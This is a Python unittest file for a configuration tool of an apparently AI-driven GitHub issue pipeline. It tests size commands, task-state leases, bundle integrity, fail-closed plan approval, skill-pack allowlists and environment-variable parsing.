    def test_normalisers(self):
        self.assertEqual(fc.norm_size('{"v": "L", "src": "human", "comment_id": 1}'), "l human\n")
        for bad in (None, "", "x", '{"v": "xl", "src": "human"}', '{"v": "m", "src": "robot"}', '[1]', '{"v": "m"}'):
            self.assertIsNone(fc.norm_size(bad), bad)
        self.assertEqual(fc.norm_json('{"b": 1, "a": [1]}', dict), '{"a":[1],"b":1}\n')
        self.assertIsNone(fc.norm_json("[1]", dict))
        self.assertIsNone(fc.norm_json("not json", (list, dict)))
        self.assertIsNone(fc.norm_json(json.dumps({"x": "y" * fc.MAX_TASK_JSON}), dict))

    def load_bundle(self, args=("--number", "12")):
        d = tempfile.mkdtemp()
        out, err = io.StringIO(), io.StringIO()
        with redirect_stdout(out), redirect_stderr(err):
            rc = fc.main(["load", "--repo", "Majowka/demo", "--out", d + "/b", "--result", d + "/r", "--operator", "/nonexistent", *args])
        return d, rc, out.getvalue().strip(), err.getvalue()

    def test_load_keeps_size_history_and_plan_in_the_digested_bundle(self):
        self.api["repos/Majowka/demo"] = {"default_branch": "main"}
        self.api["repos/Majowka/demo/commits/main"] = {"sha": SHA}
        self.api["repos/Majowka/demo/issues/12"] = {"number": 12}
        self.lease = ("ok", {"ai-factory/size": '{"v": "s", "src": "human", "comment_id": 5, "at": "2026-12-01T10:00:00Z"}',
                             "ai-factory/history": '[{"run": "a", "o": "ok"}]',
                             "ai-factory/plan": '{"sha": "0123456789abcdef", "state": "awaiting"}', "ai-factory/other": "x"})
        d, rc, line, err = self.load_bundle()
        b = d + "/b"
        self.assertEqual(rc, 0)
        self.assertEqual(self.lease_names, [fc.task_lease_name("Majowka/demo#12")])
        self.assertEqual(sorted(os.listdir(b)), ["approved-plan.json", "config.json", "history.json", "size", "size-scope"])
        self.assertEqual(open(b + "/size").read(), "s human\n")
        self.assertEqual(json.load(open(b + "/history.json")), [{"o": "ok", "run": "a"}])
        self.assertEqual(json.load(open(b + "/approved-plan.json"))["state"], "awaiting")
        self.assertEqual(json.load(open(b + "/config.json"))["task"], {"key": "Majowka/demo#12", "lease": "ok", "files": ["approved-plan.json", "history.json", "size", "size-scope"]})
        self.assertIn("Lease ok", err)
        digest = line.split(":")[1]
        self.assertEqual(digest, fc.bundle_digest(b))
        def file(name, expect):
            out = io.StringIO()
            with redirect_stdout(out), redirect_stderr(io.StringIO()):
                rc = fc.main(["file", b, name, "--expect", expect])
            return rc, out.getvalue()
        self.assertEqual(file("size", line), (0, "s human\n"))
        self.assertEqual(file("size-scope", line), (0, "run\n"))     # a person's size on the issue of the run
        self.assertEqual(file("approved-plan.json", line)[0], 0)
        self.assertEqual(file("config.json", line)[0], 2)  # only the task files
        with open(b + "/size", "w") as f:
            f.write("l human\n")                          # changed after the load: refused
        self.assertEqual(file("size", line), (3, ""))
        # write_bundle clears the directory: a later load without the files does not keep the old ones
        self.lease = ("ok", {})
        _, rc2, _, _ = self.load_bundle(("--number", "12"))
        self.assertEqual(rc2, 0)

    def size_comment(self, number, body, at, user="User", cid=1, login="kamil", perm="write", updated=None):
        self.api.setdefault(f"repos/Majowka/demo/issues/{number}/comments", []).append(
            {"id": cid, "body": body, "created_at": at, "updated_at": updated or at, "user": {"type": user, "login": login}})
        self.api[f"repos/Majowka/demo/collaborators/{login}/permission"] = {"permission": perm}

    def test_no_wait_for_an_applied_command_whose_updated_at_moved(self):
        # mm #6985 fix run: the issue's `@ai size l` is in the Lease; reactions move updated_at, an older command too
        self.api["repos/Majowka/demo/issues/12"] = {"number": 12}
        self.size_comment(12, "@ai size s", "2026-12-03T12:31:00Z", cid=6, updated="2026-12-03T12:34:36Z")  # replaced, then +1
        self.size_comment(12, "@ai size l", "2026-12-03T12:31:35Z", cid=7, updated="2026-12-03T12:34:32Z")  # applied, then +1
        size = '{"v": "l", "src": "human", "comment_id": 7, "at": "2026-12-03T12:31:35Z"}'
        self.assertIsNone(fc.pending_size_command("Majowka/demo", ["12"], {"ai-factory/size": size}))

    def test_no_wait_for_the_size_command_of_a_reader(self):
        # the reconciler never applies it, so waiting for it would cost every run of the task the whole wait
        self.api["repos/Majowka/demo/issues/12"] = {"number": 12}
        self.size_comment(12, "@ai size l", "2026-12-03T12:31:35Z", login="guest", perm="read")
        self.size_comment(12, "@ai size m", "2026-12-03T12:32:35Z", login="nobody", cid=2)
        self.api["repos/Majowka/demo/collaborators/nobody/permission"] = "HTTP 502"  # unreadable: no
        self.lease = ("ok", {})
        self.assertIsNone(fc.pending_size_command("Majowka/demo", ["12"], {}))

    def test_pending_size_command_accepts_maintain(self):
        self.api["repos/Majowka/demo/issues/12"] = {"number": 12}
        self.size_comment(12, "@ai size m", "2026-12-03T12:31:35Z", cid=9, login="maint", perm="maintain")
        self.assertEqual(fc.pending_size_command("Majowka/demo", ["12"], {}), (9, "m"))

    def test_waits_for_a_size_command_the_reconciler_has_not_applied_yet(self):
        # mm round 5: `@ai size l` at 12:31:35, the run read the Lease before the reconciler wrote it
        self.api["repos/Majowka/demo/issues/12"] = {"number": 12}
        self.size_comment(12, "@ai size L", "2026-12-03T12:31:35Z", cid=7)
        self.size_comment(12, "@ai implement: fix it", "2026-12-03T12:32:37Z", cid=8)
        size = '{"v": "l", "src": "human", "comment_id": 7, "at": "2026-12-03T12:31:35Z"}'
        self.lease = [("ok", {}), ("ok", {}), ("ok", {"ai-factory/size": size})]
        sleeps = []
        orig = fc.time.sleep
        fc.time.sleep = sleeps.append
        err = io.StringIO()
        try:
            with redirect_stderr(err):
                info, files = fc.task_files("Majowka/demo", "12")
        finally:
            fc.time.sleep = orig
        self.assertEqual(files.get("size"), "l human\n")
        self.assertEqual(len(sleeps), 2)
        self.assertIn("not in the Lease yet", err.getvalue())

    def test_no_wait_without_a_newer_size_command(self):
        self.api["repos/Majowka/demo/issues/12"] = {"number": 12}
        self.size_comment(12, "@ai size s", "2026-12-03T12:31:35Z")                 # already in the Lease
        self.size_comment(12, "@ai size m", "2026-12-03T12:40:00Z", user="Bot", cid=2)  # a Bot: never a command here
        self.size_comment(12, "@ai size xl", "2026-12-03T12:41:00Z", cid=3)          # malformed
        self.size_comment(12, "@ai size m please", "2026-12-03T12:42:00Z", cid=4)    # not the exact form
        self.lease = ("ok", {"ai-factory/size": '{"v": "s", "src": "human", "comment_id": 1, "at": "2026-12-03T12:31:35Z"}'})
        orig = fc.time.sleep
        fc.time.sleep = lambda s: self.fail("waited")
        try:
            info, files = fc.task_files("Majowka/demo", "12")
        finally:
            fc.time.sleep = orig
        self.assertEqual(files.get("size"), "s human\n")
        self.assertIsNone(fc.pending_size_command("Majowka/demo", ["99"], {}))      # unreadable comments: nothing pending

    def test_pending_size_command_of_the_allowed_bot(self):
        # canary 2026-12-07: `@ai size s` and `@ai implement` one second apart, both by the factory's App
        for repo in ("Majowka/factory-canary", "Majowka/demo"):
            self.api[f"repos/{repo}/issues/9/comments"] = [{"id": 5, "body": "@ai size s", "created_at": "2026-12-07T01:41:03Z",
                                                            "user": {"type": "Bot", "login": "klaudiuszai[bot]"}}]
        self.assertEqual(fc.pending_size_command("Majowka/factory-canary", ["9"], {}), (5, "s"))
        self.assertIsNone(fc.pending_size_command("Majowka/demo", ["9"], {}))      # the Bot counts in its one repository only

    def test_size_wait_gives_up(self):
        self.api["repos/Majowka/demo/issues/12"] = {"number": 12}
        self.size_comment(12, "@ai size m", "2026-12-03T12:31:35Z")
        self.lease = ("absent", {})
        clock = [1000.0]
        orig_sleep, orig_time = fc.time.sleep, fc.time.time
        fc.time.sleep = lambda s: clock.__setitem__(0, clock[0] + s)
        fc.time.time = lambda: clock[0]
        err = io.StringIO()
        try:
            with redirect_stderr(err):
                info, files = fc.task_files("Majowka/demo", "12")
        finally:
            fc.time.sleep, fc.time.time = orig_sleep, orig_time
        self.assertNotIn("size", files)
        self.assertEqual(info["lease"], "absent")
        self.assertIn("goes on without it", err.getvalue())

    def test_bundle_directory_is_cleared(self):
        d = tempfile.mkdtemp()
        b = d + "/b"
        fc.write_bundle(b, {"status": "ok", "config": {}}, None, [], {"size": "m human\n"})
        self.assertIn("size", os.listdir(b))
        fc.write_bundle(b, {"status": "ok", "config": {}}, None, [], None)
        self.assertEqual(sorted(os.listdir(b)), ["config.json", "labels"])
        with self.assertRaises(fc.ConfigError):
            fc.write_bundle(b, {"status": "ok", "config": {}}, None, [], {"evil.sh": "x"})

    def test_a_lease_that_cannot_be_read_is_fail_open(self):
        self.api["repos/Majowka/demo"] = {"default_branch": "main"}
        self.api["repos/Majowka/demo/commits/main"] = {"sha": SHA}
        self.api["repos/Majowka/demo/issues/12"] = {"number": 12}
        for lease in (("error", {}), ("absent", {}), ("ok", {"ai-factory/size": "garbage", "ai-factory/history": "{", "ai-factory/plan": "[1]"})):
            self.lease = lease
            d, rc, line, err = self.load_bundle()
            self.assertEqual(rc, 0, lease)
            self.assertEqual(sorted(os.listdir(d + "/b")), ["config.json"], lease)
            self.assertEqual(line.split(":")[2], "absent")
        self.lease = ("error", {})
        self.assertIn("Lease error", self.load_bundle()[3])

    def test_without_a_number_there_is_no_task_state(self):
        self.api["repos/Majowka/demo"] = {"default_branch": "main"}
        self.api["repos/Majowka/demo/commits/main"] = {"sha": SHA}
        self.lease = ("ok", {"ai-factory/size": '{"v": "s", "src": "human"}'})
        d, rc, _, _ = self.load_bundle(())
        self.assertEqual((rc, sorted(os.listdir(d + "/b")), self.lease_names), (0, ["config.json"], []))
        d, rc, _, _ = self.load_bundle(("--number", "x/y"))
        self.assertEqual((sorted(os.listdir(d + "/b")), self.lease_names), (["config.json"], []))

    def test_a_pull_request_reads_the_lease_of_its_issue(self):
        self.api["repos/Majowka/demo"] = {"default_branch": "main"}
        self.api["repos/Majowka/demo/commits/main"] = {"sha": SHA}
        self.pr(40, ref="issue-30-fix-it", user="Bot")
        self.lease = ("ok", {"ai-factory/size": '{"v": "m", "src": "human"}'})
        d, rc, _, _ = self.load_bundle(("--number", "40"))
        self.assertEqual(self.lease_names, [fc.task_lease_name("Majowka/demo#30")])
        self.assertEqual(open(d + "/b/size").read(), "m human\n")


class PlanApproval(TaskState):
    """`plan-approval`: the pipeline of a go run reads the live Lease and accepts a plan consumed by its own run name or the
    run it resumes; every other state is a refusal (3), an unreadable Lease is a refusal too (4, fail-closed)."""
    def setUp(self):
        super().setUp()
        self.sleeps = []
        self.orig_sleep = fc.time.sleep
        fc.time.sleep = lambda s: self.sleeps.append(s)
        self.api["repos/Majowka/demo/issues/12"] = {"number": 12}

    def tearDown(self):
        fc.time.sleep = self.orig_sleep
        super().tearDown()

    def ask(self, run="issue-go-77-0a1b2c3", sha7="0a1b2c3", wait=0):
        out, err = io.StringIO(), io.StringIO()
        with redirect_stdout(out), redirect_stderr(err):
            rc = fc.main(["plan-approval", "--repo", "Majowka/demo", "--number", "12", "--run", run, "--sha7", sha7, "--wait", str(wait), "--interval", "1"])
        return rc, out.getvalue().strip(), err.getvalue()

    def plan(self, **kw):
        d = {"sha": "0a1b2c3d4e5f6071", "comment_id": 99, "state": "consumed", "by": "issue-go-77-0a1b2c3", "returns": 0}
        d.update(kw)
        self.lease = ("ok", {"ai-factory/plan": json.dumps(d)})

    def test_consumed_by_the_run_itself(self):
        self.plan()
        rc, out, _ = self.ask()
        self.assertEqual((rc, json.loads(out)), (0, {"by": "issue-go-77-0a1b2c3", "comment_id": 99, "sha": "0a1b2c3d4e5f6071"}))
        self.assertEqual(self.lease_names, [fc.task_lease_name("Majowka/demo#12")])

    def test_a_resumed_run_is_accepted_with_the_prefix(self):
        self.plan()
        self.assertEqual(self.ask(run="issue-go-77-0a1b2c3-resume1")[0], 0)
        self.assertEqual(self.ask(run="issue-go-77-0a1b2c3-resume2")[0], 0)
        self.plan(by="issue-go-77-0a1b2c3-r1")
        self.assertEqual(self.ask(run="issue-go-77-0a1b2c3-r1-resume1")[0], 0)
        self.assertEqual(self.ask(run="issue-go-77-0a1b2c3")[0], 3)  # the first run of the plan is not the one that was consumed

    def test_anything_but_consumed_by_this_run_is_refused(self):
        for kw, text in (({"state": "awaiting"}, "awaiting"), ({"state": "executed"}, "executed"), ({"state": "stale"}, "stale"),
                         ({"by": "issue-go-77-ffffff0"}, "another run"), ({"by": "issue-go-77-0a1b2c3-resume1x"}, "another run"),
                         ({"sha": "ffffffffffffffff"}, "sha"), ({"comment_id": "99"}, "no comment"), ({"sha": "0a1b2c3"}, "sha")):
            self.plan(**kw)
            rc, out, err = self.ask()
            self.assertEqual((rc, out), (3, ""), kw)
            self.assertIn(text, err)
        self.lease = ("ok", {})
        self.assertEqual(self.ask()[0], 3)
        self.lease = ("ok", {"ai-factory/plan": "[1]"})
        self.assertEqual(self.ask()[0], 3)

    def test_an_unreadable_lease_is_a_refusal_not_an_approval(self):
        for status in ("error", "absent"):
            self.lease = (status, {})
            rc, out, err = self.ask()
            self.assertEqual((rc, out), (4, ""))
            self.assertIn("could not be read", err)

    def test_it_waits_for_reconcile_to_write_consumed(self):
        # reconcile writes `consumed` after it created the run: the pipeline may be first
        states = [("ok", {"ai-factory/plan": json.dumps({"sha": "0a1b2c3d4e5f6071", "comment_id": 99, "state": "awaiting"})})] * 2
        states.append(("ok", {"ai-factory/plan": json.dumps({"sha": "0a1b2c3d4e5f6071", "comment_id": 99, "state": "consumed", "by": "issue-go-77-0a1b2c3"})}))
        it = iter(states)
        self.read_lease = lambda name: next(it)
        fc.read_lease_annotations = self.read_lease
        rc, out, _ = self.ask(wait=60)
        self.assertEqual((rc, self.sleeps), (0, [1, 1]))

    def test_it_gives_up_after_the_wait(self):
        self.plan(state="awaiting")
        t = [1000.0]
        orig = fc.time.time
        fc.time.time = lambda: t[0]
        fc.time.sleep = lambda s: t.__setitem__(0, t[0] + s)
        try:
            rc, _, err = self.ask(wait=3)
        finally:
            fc.time.time = orig
        self.assertEqual(rc, 3)
        self.assertGreaterEqual(t[0], 1003.0)

    def test_malformed_arguments_are_refused_by_the_parser(self):
        for kw in ({"run": "Bad Name"}, {"sha7": "xyz"}, {"sha7": "0a1b2c"}):
            with redirect_stderr(io.StringIO()), self.assertRaises(SystemExit):
                self.ask(**kw)


class Skills(unittest.TestCase):
    OPS = {**OP, "FACTORY_ALLOWED_SKILL_PACKS": "python gitops",
           "FACTORY_SKILL_PACKS": "Majowka/mesh-manager:python Majowka/gitops:gitops,python Majowka/ai-software-factory:python"}

    def test_section_is_not_operator_only(self):
        cfg, res = norm("version: 1\nskills: {packs: [python]}\n", self.OPS)
        self.assertEqual(cfg["skills"], {"packs": ["python"]})
        self.assertEqual(res.errors, [])

    def test_pack_not_allowed_or_malformed_is_dropped(self):
        cfg, res = norm("version: 1\nskills: {packs: [python, java, 'Bad Name', python]}\n", self.OPS)
        self.assertEqual(cfg["skills"], {"packs": ["python"]})
        self.assertEqual(len(res.errors), 2)

    def test_allow_key_in_file_is_ignored(self):
        cfg, res = norm("version: 1\nskills: {packs: [java], allow: [java]}\n", self.OPS)
        self.assertNotIn("skills", cfg)
        self.assertTrue(res.warnings)

    def test_selection_core_always(self):
        self.assertEqual(fc.select_skill_packs({}, OP, "Majowka/x"), ["core"])
        self.assertEqual(fc.select_skill_packs({}, self.OPS, "Majowka/x"), ["core"])

    def test_selection_operator_entry_with_hyphenated_names(self):
        self.assertEqual(fc.select_skill_packs({}, self.OPS, "majowka/mesh-manager"), ["core", "python"])
        self.assertEqual(fc.select_skill_packs({}, self.OPS, "Majowka/ai-software-factory"), ["core", "python"])
        self.assertEqual(fc.select_skill_packs({}, self.OPS, "Majowka/gitops"), ["core", "gitops", "python"])

    def test_selection_default_and_file(self):
        op = {**self.OPS, "FACTORY_SKILL_PACKS_DEFAULT": "gitops"}
        self.assertEqual(fc.select_skill_packs({}, op, "Majowka/other"), ["core", "gitops"])
        self.assertEqual(fc.select_skill_packs({"skills": {"packs": ["python"]}}, op, "Majowka/other"), ["core", "gitops", "python"])

    def test_selection_never_beyond_allowlist(self):
        op = {**OP, "FACTORY_SKILL_PACKS_DEFAULT": "java", "FACTORY_ALLOWED_SKILL_PACKS": "python"}
        self.assertEqual(fc.select_skill_packs({"skills": {"packs": ["java"]}}, op, "o/r"), ["core"])
    def test_stacks_from_tree_finds_go_module_in_subdirectory(self):
        self.assertEqual(fc.stacks_from_tree(["README.md", "bridge-go/go.mod", "bridge-go/main.go", "app/pyproject.toml"]), ["go", "python"])

    def test_stacks_from_tree_detects_typescript(self):
        self.assertEqual(fc.stacks_from_tree(["README.md", "package.json", "src/index.ts"]), ["typescript"])
        self.assertEqual(fc.stacks_from_tree(["web/tsconfig.json", "web/src/App.tsx"]), ["typescript"])
        self.assertEqual(fc.stacks_from_tree(["node_modules/pkg/package.json", "vendor/tsconfig.json"]), [])

    def test_stacks_ignore_vendored_and_deep_paths(self):
        self.assertEqual(fc.stacks_from_tree(["vendor/x/go.mod", "web/node_modules/p/setup.py", "a/b/c/d/e/go.mod", "testdata/pytest.ini"]), [])

    def test_detect_stacks_uses_the_tree(self):
        old = fc.gh_json
        try:
            fc.gh_json = lambda path: {"tree": [{"type": "blob", "path": "bridge-go/go.mod"}, {"type": "tree", "path": "go.mod"}], "truncated": False}
            self.assertEqual(fc.detect_stacks("o/r", "a" * 40), (["go"], False))
            fc.gh_json = lambda path: {"tree": [], "truncated": True}
            self.assertEqual(fc.detect_stacks("o/r", "a" * 40), ([], True))
            def boom(path): raise RuntimeError("x")
            fc.gh_json = boom
            self.assertEqual(fc.detect_stacks("o/r", "a" * 40), ([], True))
        finally:
            fc.gh_json = old

    def test_selection_autodetect(self):
        op = {**self.OPS, "FACTORY_ALLOWED_SKILL_PACKS": "python gitops go"}
        self.assertEqual(fc.select_skill_packs({}, op, "o/r", ["go"]), ["core"])  # off by default
        on = {**op, "FACTORY_SKILLS_AUTODETECT": "on"}
        self.assertEqual(fc.select_skill_packs({}, on, "Majowka/mesh-manager", ["go", "python"]), ["core", "python", "go"])
        self.assertEqual(fc.select_skill_packs({}, {**on, "FACTORY_ALLOWED_SKILL_PACKS": "python"}, "o/r", ["go", "python"]), ["core", "python"])

    def test_skills_command_reads_stacks_from_the_bundle(self):
        import argparse
        with tempfile.TemporaryDirectory() as d:
            meta = {"schema": 1, "repo": "Majowka/mesh-manager", "status": "absent", "sha": SHA, "errors": [], "warnings": [],
                    "config": {}, "stacks": ["go", "python", "Bad Name"], "stacks_incomplete": True}
            digest = fc.write_bundle(d, meta)
            opf = os.path.join(d, "..", "skills-test.env")
            with open(opf, "w") as f:
                f.write('FACTORY_ALLOWED_SKILL_PACKS="python go"\nFACTORY_SKILLS_AUTODETECT=on\nFACTORY_SKILLS_MODE=enforce\n')
            try:
                a = argparse.Namespace(dir=d, repo="Majowka/mesh-manager", expect=f"{SHA}:{digest}:absent", operator=[opf])
                out = io.StringIO()
                with redirect_stdout(out):
                    rc = fc.cmd_skills(a)
                self.assertEqual((rc, out.getvalue().strip()), (0, "mode=enforce packs=core go python\nstacks=incomplete"))
                a.expect = f"{SHA}:{'0' * 64}:absent"
                with redirect_stdout(io.StringIO()), redirect_stderr(io.StringIO()):
                    self.assertEqual(fc.cmd_skills(a), 3)
            finally:
                os.unlink(opf)


class Validate(unittest.TestCase):
    def run_validate(self, text):
        d = tempfile.mkdtemp()
        p = os.path.join(d, "factory.yaml")
        open(p, "w").write(text)
        out = io.StringIO()
        with redirect_stdout(out):
            rc = fc.main(["validate", p, "--operator", "/nonexistent"])
        return rc, out.getvalue()

    def test_validate_exit_codes(self):
        self.assertEqual(self.run_validate("version: 1\nverify: {command: make test}\n")[0], 0)
        rc, out = self.run_validate("version: 1\nverify: {max_fix_attempts: x}\n")
        self.assertEqual(rc, 1)
        self.assertIn("error: verify.max_fix_attempts", out)
        self.assertEqual(self.run_validate("version: 1\na: &x 1\nb: *x\n")[0], 1)


class EnvInt(unittest.TestCase):
    def get(self, value):
        from unittest import mock
        with mock.patch.dict(os.environ, {"FACTORY_SIZE_WAIT_SECONDS": value}):
            err = io.StringIO()
            with redirect_stderr(err):
                got = fc._env_int("FACTORY_SIZE_WAIT_SECONDS", 240)
        return got, err.getvalue()

    def test_missing_defaults_to_the_default(self):
        from unittest import mock
        with mock.patch.dict(os.environ, {}, clear=True):
            self.assertEqual(fc._env_int("FACTORY_SIZE_WAIT_SECONDS", 240), 240)

    def test_empty_keeps_the_old_zero(self):
        self.assertEqual(self.get(""), (0, ""))

    def test_a_valid_value_is_used(self):
        self.assertEqual(self.get(" 90 "), (90, ""))

    def test_an_invalid_value_falls_back_and_warns(self):
        got, err = self.get("240s")
        self.assertEqual(got, 240)
        self.assertIn("FACTORY_SIZE_WAIT_SECONDS", err)

    def test_the_module_level_constant_is_an_int(self):
        self.assertIsInstance(fc.SIZE_WAIT_SECONDS, int)

    def test_an_invalid_value_does_not_break_import(self):
        r = subprocess.run([sys.executable, "-c", "import factory_config"], cwd=os.path.join(os.path.dirname(__file__), "..", "factory-config"),
                           env=dict(os.environ, FACTORY_SIZE_WAIT_SECONDS="240s"), capture_output=True, text=True)
        self.assertEqual(r.returncode, 0, r.stderr)


if __name__ == "__main__":
    unittest.main()
